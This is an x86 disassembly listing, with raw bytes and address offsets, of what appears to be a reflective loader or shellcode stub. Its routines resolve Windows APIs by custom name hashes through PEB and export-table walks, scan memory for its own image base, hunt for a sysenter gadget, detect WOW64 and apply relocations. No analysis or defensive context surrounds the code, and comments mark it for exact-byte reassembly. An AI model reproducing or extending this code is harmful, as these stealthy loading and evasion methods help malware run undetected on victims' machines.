00000e42: 89 b3 0c 01 00 00          mov dword ptr [ebx + 0x10c], esi
00000e48: 83 c4 30                   add esp, 0x30
00000e4b: 5b                         pop ebx
00000e4c: 5e                         pop esi
00000e4d: 5f                         pop edi
00000e4e: c3                         ret
00000e4f: 90                         nop
00000e50: 8b 44 24 04                mov eax, dword ptr [esp + 4]
00000e54: 8d 50 e0                   lea edx, [eax - 0x20]
00000e57: 3c 60                      cmp al, 0x60
00000e59: 0f 47 c2                   cmova eax, edx
00000e5c: c3                         ret
00000e5d: 90                         nop
00000e5e: 90                         nop
00000e5f: 90                         nop
00000e60: 53                         push ebx
00000e61: 83 ec 18                   sub esp, 0x18
00000e64: 8b 5c 24 20                mov ebx, dword ptr [esp + 0x20]
00000e68: 8b 43 04                   mov eax, dword ptr [ebx + 4]
00000e6b: 89 1c 24                   mov dword ptr [esp], ebx
00000e6e: c7 44 24 04 85 24 e6 2b    mov dword ptr [esp + 4], 0x2be62485   ; API hash 0x2be62485 -> LoadLibraryExA
00000e76: 89 44 24 08                mov dword ptr [esp + 8], eax
00000e7a: e8 21 01 00 00             call 0xfa0
00000e7f: 8b 54 24 28                mov edx, dword ptr [esp + 0x28]
00000e83: 89 43 58                   mov dword ptr [ebx + 0x58], eax
00000e86: 89 54 24 08                mov dword ptr [esp + 8], edx
00000e8a: 8b 54 24 24                mov edx, dword ptr [esp + 0x24]
00000e8e: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00000e96: 89 14 24                   mov dword ptr [esp], edx
00000e99: ff d0                      call eax
00000e9b: 83 ec 0c                   sub esp, 0xc
00000e9e: 83 c4 18                   add esp, 0x18
00000ea1: 5b                         pop ebx
00000ea2: c3                         ret
00000ea3: 90                         nop
00000ea4: 90                         nop
00000ea5: 90                         nop
00000ea6: 90                         nop
00000ea7: 90                         nop
00000ea8: 90                         nop
00000ea9: 90                         nop
00000eaa: 90                         nop
00000eab: 90                         nop
00000eac: 90                         nop
00000ead: 90                         nop
00000eae: 90                         nop
00000eaf: 90                         nop
00000eb0: 55                         push ebp
00000eb1: 57                         push edi
00000eb2: 56                         push esi
00000eb3: 53                         push ebx
00000eb4: 31 db                      xor ebx, ebx
00000eb6: 83 ec 3c                   sub esp, 0x3c
00000eb9: 8b 6c 24 54                mov ebp, dword ptr [esp + 0x54]
00000ebd: 8d 44 24 2c                lea eax, [esp + 0x2c]
00000ec1: 8b 7c 24 50                mov edi, dword ptr [esp + 0x50]
00000ec5: c7 44 24 2c 00 00 00 00    mov dword ptr [esp + 0x2c], 0
00000ecd: 89 44 24 10                mov dword ptr [esp + 0x10], eax
00000ed1: 0f b7 c5                   movzx eax, bp
00000ed4: c7 44 24 14 00 00 00 00    mov dword ptr [esp + 0x14], 0
00000edc: 89 44 24 04                mov dword ptr [esp + 4], eax
00000ee0: 8b 44 24 58                mov eax, dword ptr [esp + 0x58]
00000ee4: c7 44 24 0c 00 00 00 00    mov dword ptr [esp + 0xc], 0
00000eec: c7 44 24 08 48 01 00 00    mov dword ptr [esp + 8], 0x148
00000ef4: 89 04 24                   mov dword ptr [esp], eax
00000ef7: ff 57 2c                   call dword ptr [edi + 0x2c]
00000efa: 83 ec 18                   sub esp, 0x18
00000efd: 85 c0                      test eax, eax
00000eff: 75 4f                      jne 0xf50
00000f01: 8b 44 24 2c                mov eax, dword ptr [esp + 0x2c]
00000f05: 89 ee                      mov esi, ebp
00000f07: 89 c3                      mov ebx, eax
00000f09: 85 c0                      test eax, eax
00000f0b: 75 09                      jne 0xf16
00000f0d: eb 30                      jmp 0xf3f
00000f0f: 90                         nop
00000f10: 8b 1b                      mov ebx, dword ptr [ebx]
00000f12: 85 db                      test ebx, ebx
00000f14: 74 29                      je 0xf3f
00000f16: 66 39 73 08                cmp word ptr [ebx + 8], si
00000f1a: 75 f4                      jne 0xf10
00000f1c: 66 83 fd 10                cmp bp, 0x10
00000f20: 74 3e                      je 0xf60
00000f22: 8b 5b 18                   mov ebx, dword ptr [ebx + 0x18]
00000f25: 89 1c 24                   mov dword ptr [esp], ebx
00000f28: e8 f3 14 00 00             call 0x2420
00000f2d: 89 1c 24                   mov dword ptr [esp], ebx
00000f30: 89 44 24 04                mov dword ptr [esp + 4], eax
00000f34: e8 d7 06 00 00             call 0x1610
00000f39: 89 c3                      mov ebx, eax
00000f3b: 8b 44 24 2c                mov eax, dword ptr [esp + 0x2c]
00000f3f: c7 44 24 04 01 00 00 00    mov dword ptr [esp + 4], 1
00000f47: 89 04 24                   mov dword ptr [esp], eax
00000f4a: ff 57 30                   call dword ptr [edi + 0x30]
00000f4d: 83 ec 08                   sub esp, 8
00000f50: 83 c4 3c                   add esp, 0x3c
00000f53: 89 d8                      mov eax, ebx
00000f55: 5b                         pop ebx
00000f56: 5e                         pop esi
00000f57: 5f                         pop edi
00000f58: 5d                         pop ebp
00000f59: c3                         ret
00000f5a: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
00000f60: 8b 5b 1c                   mov ebx, dword ptr [ebx + 0x1c]
00000f63: eb c0                      jmp 0xf25
00000f65: 90                         nop
00000f66: 90                         nop
00000f67: 90                         nop
00000f68: 90                         nop
00000f69: 90                         nop
00000f6a: 90                         nop
00000f6b: 90                         nop
00000f6c: 90                         nop
00000f6d: 90                         nop
00000f6e: 90                         nop
00000f6f: 90                         nop
00000f70: 8b 54 24 04                mov edx, dword ptr [esp + 4]
00000f74: 89 d0                      mov eax, edx
00000f76: 83 f0 09                   xor eax, 9
00000f79: 01 c2                      add edx, eax
00000f7b: 89 d0                      mov eax, edx
00000f7d: c1 e0 0d                   shl eax, 0xd
00000f80: 31 d0                      xor eax, edx
00000f82: 89 c2                      mov edx, eax
00000f84: c1 ea 13                   shr edx, 0x13
00000f87: 01 d0                      add eax, edx
00000f89: c3                         ret
00000f8a: 90                         nop
00000f8b: 90                         nop
00000f8c: 90                         nop
00000f8d: 90                         nop
00000f8e: 90                         nop
00000f8f: 90                         nop
00000f90: e9 db ff ff ff             jmp 0xf70   ; GAS-encoding override (exact bytes)
00000f95: 90                         nop
00000f96: 90                         nop
00000f97: 90                         nop
00000f98: 90                         nop
00000f99: 90                         nop
00000f9a: 90                         nop
00000f9b: 90                         nop
00000f9c: 90                         nop
00000f9d: 90                         nop
00000f9e: 90                         nop
00000f9f: 90                         nop
; --- API export resolver (PEB export directory walk, custom name hash) ---
00000fa0: 55                         push ebp
00000fa1: 57                         push edi
00000fa2: 56                         push esi
00000fa3: 53                         push ebx
00000fa4: 83 ec 3c                   sub esp, 0x3c
00000fa7: 8b 4c 24 58                mov ecx, dword ptr [esp + 0x58]
00000fab: 8b 41 3c                   mov eax, dword ptr [ecx + 0x3c]
00000fae: 01 c8                      add eax, ecx
00000fb0: 8b 78 78                   mov edi, dword ptr [eax + 0x78]
00000fb3: 89 44 24 1c                mov dword ptr [esp + 0x1c], eax
00000fb7: 01 cf                      add edi, ecx
00000fb9: 8b 47 24                   mov eax, dword ptr [edi + 0x24]
00000fbc: 8b 5f 20                   mov ebx, dword ptr [edi + 0x20]
00000fbf: 89 44 24 14                mov dword ptr [esp + 0x14], eax
00000fc3: 8b 47 1c                   mov eax, dword ptr [edi + 0x1c]
00000fc6: 01 cb                      add ebx, ecx
00000fc8: 89 44 24 18                mov dword ptr [esp + 0x18], eax
00000fcc: 8b 47 18                   mov eax, dword ptr [edi + 0x18]
00000fcf: 85 c0                      test eax, eax
00000fd1: 74 6d                      je 0x1040
00000fd3: 31 f6                      xor esi, esi
00000fd5: 89 f5                      mov ebp, esi
00000fd7: 89 fe                      mov esi, edi
00000fd9: eb 10                      jmp 0xfeb
00000fdb: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
00000fdf: 90                         nop
00000fe0: 83 c5 01                   add ebp, 1
00000fe3: 83 c3 04                   add ebx, 4
00000fe6: 39 6e 18                   cmp dword ptr [esi + 0x18], ebp
00000fe9: 76 55                      jbe 0x1040
00000feb: 8b 7c 24 58                mov edi, dword ptr [esp + 0x58]
00000fef: 03 3b                      add edi, dword ptr [ebx]
00000ff1: 89 3c 24                   mov dword ptr [esp], edi
00000ff4: e8 b7 05 00 00             call 0x15b0
00000ff9: 3b 44 24 54                cmp eax, dword ptr [esp + 0x54]
00000ffd: 75 e1                      jne 0xfe0
00000fff: 8b 44 24 14                mov eax, dword ptr [esp + 0x14]
00001003: 8b 54 24 58                mov edx, dword ptr [esp + 0x58]
00001007: 89 ee                      mov esi, ebp
00001009: 8b 4c 24 1c                mov ecx, dword ptr [esp + 0x1c]
0000100d: 8d 04 70                   lea eax, [eax + esi*2]
00001010: 0f b7 04 10                movzx eax, word ptr [eax + edx]
00001014: 8b 54 24 18                mov edx, dword ptr [esp + 0x18]
00001018: 8d 04 82                   lea eax, [edx + eax*4]
0000101b: 8b 54 24 58                mov edx, dword ptr [esp + 0x58]
0000101f: 8b 04 10                   mov eax, dword ptr [eax + edx]
00001022: 8b 51 78                   mov edx, dword ptr [ecx + 0x78]
00001025: 39 d0                      cmp eax, edx
00001027: 76 07                      jbe 0x1030
00001029: 03 51 7c                   add edx, dword ptr [ecx + 0x7c]
0000102c: 39 d0                      cmp eax, edx
0000102e: 72 20                      jb 0x1050
00001030: 03 44 24 58                add eax, dword ptr [esp + 0x58]
00001034: 83 c4 3c                   add esp, 0x3c
00001037: 5b                         pop ebx
00001038: 5e                         pop esi
00001039: 5f                         pop edi
0000103a: 5d                         pop ebp
0000103b: c3                         ret
0000103c: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
00001040: 83 c4 3c                   add esp, 0x3c
00001043: 31 c0                      xor eax, eax
00001045: 5b                         pop ebx
00001046: 5e                         pop esi
00001047: 5f                         pop edi
00001048: 5d                         pop ebp
00001049: c3                         ret
0000104a: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
00001050: 89 3c 24                   mov dword ptr [esp], edi
00001053: 89 7c 24 2c                mov dword ptr [esp + 0x2c], edi
00001057: c7 44 24 24 00 00 00 00    mov dword ptr [esp + 0x24], 0
0000105f: c7 44 24 28 00 00 00 00    mov dword ptr [esp + 0x28], 0
00001067: e8 b4 13 00 00             call 0x2420
0000106c: c7 44 24 08 00 00 00 00    mov dword ptr [esp + 8], 0
00001074: 66 89 44 24 28             mov word ptr [esp + 0x28], ax
00001079: 83 c0 01                   add eax, 1
0000107c: 66 89 44 24 2a             mov word ptr [esp + 0x2a], ax
00001081: 8d 44 24 24                lea eax, [esp + 0x24]
00001085: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
00001089: 8d 44 24 28                lea eax, [esp + 0x28]
0000108d: 89 44 24 04                mov dword ptr [esp + 4], eax
00001091: 8b 44 24 58                mov eax, dword ptr [esp + 0x58]
00001095: 89 04 24                   mov dword ptr [esp], eax
00001098: 8b 44 24 50                mov eax, dword ptr [esp + 0x50]
0000109c: ff 50 6c                   call dword ptr [eax + 0x6c]
0000109f: 83 ec 10                   sub esp, 0x10
000010a2: 8b 44 24 24                mov eax, dword ptr [esp + 0x24]
000010a6: 83 c4 3c                   add esp, 0x3c
000010a9: 5b                         pop ebx
000010aa: 5e                         pop esi
000010ab: 5f                         pop edi
000010ac: 5d                         pop ebp
000010ad: c3                         ret
000010ae: 90                         nop
000010af: 90                         nop
; --- PEB module lookup by uppercase UTF-16LE module-name hash ---
000010b0: 55                         push ebp
000010b1: 57                         push edi
000010b2: 56                         push esi
000010b3: 53                         push ebx
000010b4: 81 ec 8c 00 00 00          sub esp, 0x8c
000010ba: 64 a1 30 00 00 00          mov eax, dword ptr fs:[0x30]
000010c0: 8b 40 0c                   mov eax, dword ptr [eax + 0xc]
000010c3: 8b 9c 24 a4 00 00 00       mov ebx, dword ptr [esp + 0xa4]
000010ca: 8b 70 0c                   mov esi, dword ptr [eax + 0xc]
000010cd: 85 f6                      test esi, esi
000010cf: 75 25                      jne 0x10f6
000010d1: e9 9a 00 00 00             jmp 0x1170
000010d6: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
000010dd: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
000010e0: 89 14 24                   mov dword ptr [esp], edx
000010e3: e8 a8 05 00 00             call 0x1690
000010e8: 39 d8                      cmp eax, ebx
000010ea: 0f 84 8d 00 00 00          je 0x117d
000010f0: 8b 36                      mov esi, dword ptr [esi]
000010f2: 85 f6                      test esi, esi
000010f4: 74 7a                      je 0x1170
000010f6: 8b 56 18                   mov edx, dword ptr [esi + 0x18]
000010f9: 85 d2                      test edx, edx
000010fb: 74 73                      je 0x1170
000010fd: 8b 56 30                   mov edx, dword ptr [esi + 0x30]
00001100: 85 d2                      test edx, edx
00001102: 74 6c                      je 0x1170
00001104: 85 db                      test ebx, ebx
00001106: 75 d8                      jne 0x10e0
00001108: 0f b7 6e 2c                movzx ebp, word ptr [esi + 0x2c]
0000110c: 8d 7c 24 20                lea edi, [esp + 0x20]
00001110: b9 18 00 00 00             mov ecx, 0x18
00001115: 89 d8                      mov eax, ebx
00001117: f3 ab                      rep stosd dword ptr es:[edi], eax
00001119: c7 44 24 1c 00 00 00 00    mov dword ptr [esp + 0x1c], 0
00001121: 85 ed                      test ebp, ebp
00001123: 74 20                      je 0x1145
00001125: 31 ff                      xor edi, edi
00001127: 31 c0                      xor eax, eax
00001129: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
00001130: 0f b6 0c 0a                movzx ecx, byte ptr [edx + ecx]
00001134: 83 c7 01                   add edi, 1
00001137: 88 4c 04 1c                mov byte ptr [esp + eax + 0x1c], cl
0000113b: 0f b7 c7                   movzx eax, di
0000113e: 8d 0c 00                   lea ecx, [eax + eax]
00001141: 39 e9                      cmp ecx, ebp
00001143: 7c eb                      jl 0x1130
00001145: 8d 44 24 1c                lea eax, [esp + 0x1c]
00001149: 89 44 24 04                mov dword ptr [esp + 4], eax
0000114d: 8b 84 24 a0 00 00 00       mov eax, dword ptr [esp + 0xa0]
00001154: 89 04 24                   mov dword ptr [esp], eax
00001157: e8 c4 00 00 00             call 0x1220
0000115c: 85 c0                      test eax, eax
0000115e: 74 90                      je 0x10f0
00001160: 8b 46 18                   mov eax, dword ptr [esi + 0x18]
00001163: 81 c4 8c 00 00 00          add esp, 0x8c
00001169: 5b                         pop ebx
0000116a: 5e                         pop esi
0000116b: 5f                         pop edi
0000116c: 5d                         pop ebp
0000116d: c3                         ret
0000116e: 66 90                      nop   ; GAS-encoding override (exact bytes)
00001170: 31 c0                      xor eax, eax
00001172: 81 c4 8c 00 00 00          add esp, 0x8c
00001178: 5b                         pop ebx
00001179: 5e                         pop esi
0000117a: 5f                         pop edi
0000117b: 5d                         pop ebp
0000117c: c3                         ret
0000117d: 8b 84 24 a8 00 00 00       mov eax, dword ptr [esp + 0xa8]
00001184: 85 c0                      test eax, eax
00001186: 74 d8                      je 0x1160
00001188: 8b 46 28                   mov eax, dword ptr [esi + 0x28]
0000118b: eb e5                      jmp 0x1172
0000118d: 90                         nop
0000118e: 90                         nop
0000118f: 90                         nop
00001190: 64 a1 30 00 00 00          mov eax, dword ptr fs:[0x30]
00001196: 8b 40 0c                   mov eax, dword ptr [eax + 0xc]
00001199: eb 08                      jmp 0x11a3
0000119b: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
0000119f: 90                         nop
000011a0: 83 e8 01                   sub eax, 1
000011a3: 66 81 38 4d 5a             cmp word ptr [eax], 0x5a4d   ; literal "MZ"
000011a8: 75 f6                      jne 0x11a0
000011aa: 8b 50 3c                   mov edx, dword ptr [eax + 0x3c]
000011ad: 8d 4a c0                   lea ecx, [edx - 0x40]
000011b0: 81 f9 bf 03 00 00          cmp ecx, 0x3bf
000011b6: 77 e8                      ja 0x11a0
000011b8: 81 3c 10 50 45 00 00       cmp dword ptr [eax + edx], 0x4550
000011bf: 75 df                      jne 0x11a0
000011c1: c3                         ret
000011c2: 90                         nop
000011c3: 90                         nop
000011c4: 90                         nop
000011c5: 90                         nop
000011c6: 90                         nop
000011c7: 90                         nop
000011c8: 90                         nop
000011c9: 90                         nop
000011ca: 90                         nop
000011cb: 90                         nop
000011cc: 90                         nop
000011cd: 90                         nop
000011ce: 90                         nop
000011cf: 90                         nop
000011d0: 8b 44 24 04                mov eax, dword ptr [esp + 4]
000011d4: 8d 50 14                   lea edx, [eax + 0x14]
000011d7: eb 0e                      jmp 0x11e7
000011d9: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
000011e0: 83 c0 01                   add eax, 1
000011e3: 39 c2                      cmp edx, eax
000011e5: 74 19                      je 0x1200
000011e7: 80 38 0f                   cmp byte ptr [eax], 0xf
000011ea: 75 f4                      jne 0x11e0
000011ec: 80 78 01 34                cmp byte ptr [eax + 1], 0x34
000011f0: 75 ee                      jne 0x11e0
000011f2: 80 78 02 c3                cmp byte ptr [eax + 2], 0xc3
000011f6: 75 e8                      jne 0x11e0
000011f8: c3                         ret
000011f9: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
00001200: 31 c0                      xor eax, eax
00001202: c3                         ret
00001203: 90                         nop
00001204: 90                         nop
00001205: 90                         nop
00001206: 90                         nop
00001207: 90                         nop
00001208: 90                         nop
00001209: 90                         nop
0000120a: 90                         nop
0000120b: 90                         nop
0000120c: 90                         nop
0000120d: 90                         nop
0000120e: 90                         nop
0000120f: 90                         nop
00001210: 64 a1 c0 00 00 00          mov eax, dword ptr fs:[0xc0]
00001216: 85 c0                      test eax, eax
00001218: 0f 95 c0                   setne al
0000121b: 0f b6 c0                   movzx eax, al
0000121e: c3                         ret
0000121f: 90                         nop
00001220: 55                         push ebp
00001221: 57                         push edi
00001222: 56                         push esi
00001223: 53                         push ebx
00001224: 81 ec dc 00 00 00          sub esp, 0xdc
0000122a: 8b b4 24 f0 00 00 00       mov esi, dword ptr [esp + 0xf0]
00001231: 8b ac 24 f4 00 00 00       mov ebp, dword ptr [esp + 0xf4]
00001238: 85 f6                      test esi, esi
0000123a: 0f 84 80 01 00 00          je 0x13c0
00001240: 85 ed                      test ebp, ebp
00001242: 0f 84 78 01 00 00          je 0x13c0
00001248: 0f b6 06                   movzx eax, byte ptr [esi]
0000124b: 31 d2                      xor edx, edx
0000124d: 84 c0                      test al, al
0000124f: 0f 84 bb 01 00 00          je 0x1410
00001255: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
00001258: 83 c2 01                   add edx, 1
0000125b: 80 3c 16 00                cmp byte ptr [esi + edx], 0
0000125f: 75 f7                      jne 0x1258
00001261: 89 54 24 04                mov dword ptr [esp + 4], edx
00001265: 0f b6 55 00                movzx edx, byte ptr [ebp]
00001269: 84 d2                      test dl, dl
0000126b: 0f 84 77 01 00 00          je 0x13e8
00001271: 31 c9                      xor ecx, ecx
00001273: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
00001277: 90                         nop
00001278: 83 c1 01                   add ecx, 1
0000127b: 80 7c 0d 00 00             cmp byte ptr [ebp + ecx], 0
00001280: 75 f6                      jne 0x1278
00001282: 8b 7c 24 04                mov edi, dword ptr [esp + 4]
00001286: 89 0c 24                   mov dword ptr [esp], ecx
00001289: 8d 5c 24 14                lea ebx, [esp + 0x14]
0000128d: 85 ff                      test edi, edi
0000128f: 7e 45                      jle 0x12d6
00001291: 89 ac 24 f4 00 00 00       mov dword ptr [esp + 0xf4], ebp
00001298: 31 c9                      xor ecx, ecx
0000129a: 8b 6c 24 04                mov ebp, dword ptr [esp + 4]
0000129e: 8d 5c 24 14                lea ebx, [esp + 0x14]
000012a2: 88 54 24 08                mov byte ptr [esp + 8], dl
000012a6: eb 0c                      jmp 0x12b4
000012a8: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
000012af: 90                         nop
000012b0: 0f b6 04 0e                movzx eax, byte ptr [esi + ecx]
000012b4: 8d 50 bf                   lea edx, [eax - 0x41]
000012b7: 8d 78 20                   lea edi, [eax + 0x20]
000012ba: 80 fa 1a                   cmp dl, 0x1a
000012bd: 0f 42 c7                   cmovb eax, edi
000012c0: 88 04 0b                   mov byte ptr [ebx + ecx], al
000012c3: 83 c1 01                   add ecx, 1
000012c6: 39 e9                      cmp ecx, ebp
000012c8: 7c e6                      jl 0x12b0
000012ca: 0f b6 54 24 08             movzx edx, byte ptr [esp + 8]
000012cf: 8b ac 24 f4 00 00 00       mov ebp, dword ptr [esp + 0xf4]
000012d6: 8b 34 24                   mov esi, dword ptr [esp]
000012d9: 85 f6                      test esi, esi
000012db: 0f 8e 1f 01 00 00          jle 0x1400
000012e1: 8d 4c 24 78                lea ecx, [esp + 0x78]
000012e5: 89 5c 24 08                mov dword ptr [esp + 8], ebx
000012e9: 31 c0                      xor eax, eax
000012eb: 8b 1c 24                   mov ebx, dword ptr [esp]
000012ee: 89 cf                      mov edi, ecx
000012f0: eb 0b                      jmp 0x12fd
000012f2: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
000012f8: 0f b6 54 05 00             movzx edx, byte ptr [ebp + eax]
000012fd: 8d 4a bf                   lea ecx, [edx - 0x41]
00001300: 8d 72 20                   lea esi, [edx + 0x20]
00001303: 80 f9 1a                   cmp cl, 0x1a
00001306: 0f 42 d6                   cmovb edx, esi
00001309: 88 14 07                   mov byte ptr [edi + eax], dl
0000130c: 83 c0 01                   add eax, 1
0000130f: 39 d8                      cmp eax, ebx
00001311: 75 e5                      jne 0x12f8
00001313: 8b 5c 24 08                mov ebx, dword ptr [esp + 8]
00001317: 89 f9                      mov ecx, edi
00001319: 8b 44 24 04                mov eax, dword ptr [esp + 4]
0000131d: 89 ce                      mov esi, ecx
0000131f: c6 44 04 14 00             mov byte ptr [esp + eax + 0x14], 0
00001324: 8b 04 24                   mov eax, dword ptr [esp]
00001327: c6 44 04 78 00             mov byte ptr [esp + eax + 0x78], 0
0000132c: 31 c0                      xor eax, eax
0000132e: eb 0b                      jmp 0x133b
00001330: 83 c0 01                   add eax, 1
00001333: 38 ca                      cmp dl, cl
00001335: 0f 85 95 00 00 00          jne 0x13d0
0000133b: 0f b6 14 03                movzx edx, byte ptr [ebx + eax]
0000133f: 0f b6 0c 06                movzx ecx, byte ptr [esi + eax]
00001343: 84 d2                      test dl, dl
00001345: 75 e9                      jne 0x1330
00001347: 89 f0                      mov eax, esi
00001349: 89 ce                      mov esi, ecx
0000134b: 89 c1                      mov ecx, eax
0000134d: 89 f0                      mov eax, esi
0000134f: 0f b6 d0                   movzx edx, al
00001352: f7 da                      neg edx
00001354: b8 01 00 00 00             mov eax, 1
00001359: 85 d2                      test edx, edx
0000135b: 74 58                      je 0x13b5
0000135d: 0f b6 6c 24 78             movzx ebp, byte ptr [esp + 0x78]
00001362: 89 ea                      mov edx, ebp
00001364: 84 d2                      test dl, dl
00001366: 74 4d                      je 0x13b5
00001368: 0f b6 7c 24 14             movzx edi, byte ptr [esp + 0x14]
0000136d: 89 fa                      mov edx, edi
0000136f: 84 d2                      test dl, dl
00001371: 74 42                      je 0x13b5
00001373: 89 de                      mov esi, ebx
00001375: 89 f8                      mov eax, edi
00001377: 89 eb                      mov ebx, ebp
00001379: 89 f5                      mov ebp, esi
0000137b: eb 12                      jmp 0x138f
0000137d: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
00001380: 0f b6 46 01                movzx eax, byte ptr [esi + 1]
00001384: 83 c6 01                   add esi, 1
00001387: 84 c0                      test al, al
00001389: 0f 84 b1 00 00 00          je 0x1440
0000138f: 38 c3                      cmp bl, al
00001391: 75 ed                      jne 0x1380
00001393: 89 da                      mov edx, ebx
00001395: 31 c0                      xor eax, eax
00001397: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
0000139e: 66 90                      nop   ; GAS-encoding override (exact bytes)
000013a0: 38 14 06                   cmp byte ptr [esi + eax], dl
000013a3: 75 db                      jne 0x1380
000013a5: 83 c0 01                   add eax, 1
000013a8: 0f b6 14 01                movzx edx, byte ptr [ecx + eax]
000013ac: 84 d2                      test dl, dl
000013ae: 75 f0                      jne 0x13a0
000013b0: b8 01 00 00 00             mov eax, 1
000013b5: 81 c4 dc 00 00 00          add esp, 0xdc
000013bb: 5b                         pop ebx
000013bc: 5e                         pop esi
000013bd: 5f                         pop edi
000013be: 5d                         pop ebp
000013bf: c3                         ret
000013c0: 81 c4 dc 00 00 00          add esp, 0xdc
000013c6: 31 c0                      xor eax, eax
000013c8: 5b                         pop ebx
000013c9: 5e                         pop esi
000013ca: 5f                         pop edi
000013cb: 5d                         pop ebp
000013cc: c3                         ret
000013cd: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
000013d0: 89 f0                      mov eax, esi
000013d2: 89 ce                      mov esi, ecx
000013d4: 89 c1                      mov ecx, eax
000013d6: 89 f0                      mov eax, esi
000013d8: 0f b6 f0                   movzx esi, al
000013db: 29 f2                      sub edx, esi
000013dd: e9 72 ff ff ff             jmp 0x1354
000013e2: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
000013e8: 8b 4c 24 04                mov ecx, dword ptr [esp + 4]
000013ec: c7 04 24 00 00 00 00       mov dword ptr [esp], 0
000013f3: 85 c9                      test ecx, ecx
000013f5: 0f 8f 96 fe ff ff          jg 0x1291
000013fb: 8d 5c 24 14                lea ebx, [esp + 0x14]
000013ff: 90                         nop
00001400: 8d 4c 24 78                lea ecx, [esp + 0x78]
00001404: e9 10 ff ff ff             jmp 0x1319
00001409: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
00001410: 0f b6 55 00                movzx edx, byte ptr [ebp]
00001414: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
0000141c: 84 d2                      test dl, dl
0000141e: 0f 85 4d fe ff ff          jne 0x1271
00001424: c7 04 24 00 00 00 00       mov dword ptr [esp], 0
0000142b: 8d 5c 24 14                lea ebx, [esp + 0x14]
0000142f: 8d 4c 24 78                lea ecx, [esp + 0x78]
00001433: e9 e1 fe ff ff             jmp 0x1319
00001438: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
0000143f: 90                         nop
00001440: 89 e8                      mov eax, ebp
00001442: 89 dd                      mov ebp, ebx
00001444: 89 c3                      mov ebx, eax
00001446: 89 e8                      mov eax, ebp
00001448: eb 15                      jmp 0x145f
0000144a: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
00001450: 0f b6 41 01                movzx eax, byte ptr [ecx + 1]
00001454: 83 c1 01                   add ecx, 1
00001457: 84 c0                      test al, al
00001459: 0f 84 61 ff ff ff          je 0x13c0
0000145f: 89 fa                      mov edx, edi
00001461: 38 c2                      cmp dl, al
00001463: 75 eb                      jne 0x1450
00001465: 31 c0                      xor eax, eax
00001467: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
0000146e: 66 90                      nop   ; GAS-encoding override (exact bytes)
00001470: 38 14 01                   cmp byte ptr [ecx + eax], dl
00001473: 75 db                      jne 0x1450
00001475: 83 c0 01                   add eax, 1
00001478: 0f b6 14 03                movzx edx, byte ptr [ebx + eax]
0000147c: 84 d2                      test dl, dl
0000147e: 75 f0                      jne 0x1470
00001480: e9 2b ff ff ff             jmp 0x13b0
00001485: 90                         nop
00001486: 90                         nop
00001487: 90                         nop
00001488: 90                         nop
00001489: 90                         nop
0000148a: 90                         nop
0000148b: 90                         nop
0000148c: 90                         nop
0000148d: 90                         nop
0000148e: 90                         nop
0000148f: 90                         nop
00001490: 55                         push ebp
00001491: 57                         push edi
00001492: 56                         push esi
00001493: 53                         push ebx
00001494: 8b 44 24 14                mov eax, dword ptr [esp + 0x14]
00001498: 8b 90 a4 00 00 00          mov edx, dword ptr [eax + 0xa4]
0000149e: 85 d2                      test edx, edx
000014a0: 74 6e                      je 0x1510
000014a2: 8b 7c 24 18                mov edi, dword ptr [esp + 0x18]
000014a6: 8b b0 a0 00 00 00          mov esi, dword ptr [eax + 0xa0]
000014ac: 8b 1f                      mov ebx, dword ptr [edi]
000014ae: 01 de                      add esi, ebx
000014b0: 8b 56 04                   mov edx, dword ptr [esi + 4]
000014b3: 89 f7                      mov edi, esi
000014b5: 85 d2                      test edx, edx
000014b7: 74 57                      je 0x1510
000014b9: 89 dd                      mov ebp, ebx
000014bb: 2b 68 34                   sub ebp, dword ptr [eax + 0x34]
000014be: 66 90                      nop   ; GAS-encoding override (exact bytes)
000014c0: 83 ea 08                   sub edx, 8
000014c3: 8d 46 08                   lea eax, [esi + 8]
000014c6: 03 1f                      add ebx, dword ptr [edi]
000014c8: 89 d1                      mov ecx, edx
000014ca: 83 e1 fe                   and ecx, 0xfffffffe
000014cd: 01 c1                      add ecx, eax
000014cf: d1 ea                      shr edx, 1
000014d1: 74 24                      je 0x14f7
000014d3: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
000014d7: 90                         nop
000014d8: 0f b6 50 01                movzx edx, byte ptr [eax + 1]
000014dc: 83 e2 f0                   and edx, 0xfffffff0
000014df: 80 fa 30                   cmp dl, 0x30
000014e2: 75 0c                      jne 0x14f0
000014e4: 0f b7 10                   movzx edx, word ptr [eax]
000014e7: 81 e2 ff 0f 00 00          and edx, 0xfff
000014ed: 01 2c 1a                   add dword ptr [edx + ebx], ebp
000014f0: 83 c0 02                   add eax, 2
000014f3: 39 c8                      cmp eax, ecx
000014f5: 75 e1                      jne 0x14d8
000014f7: 03 77 04                   add esi, dword ptr [edi + 4]
000014fa: 8b 56 04                   mov edx, dword ptr [esi + 4]
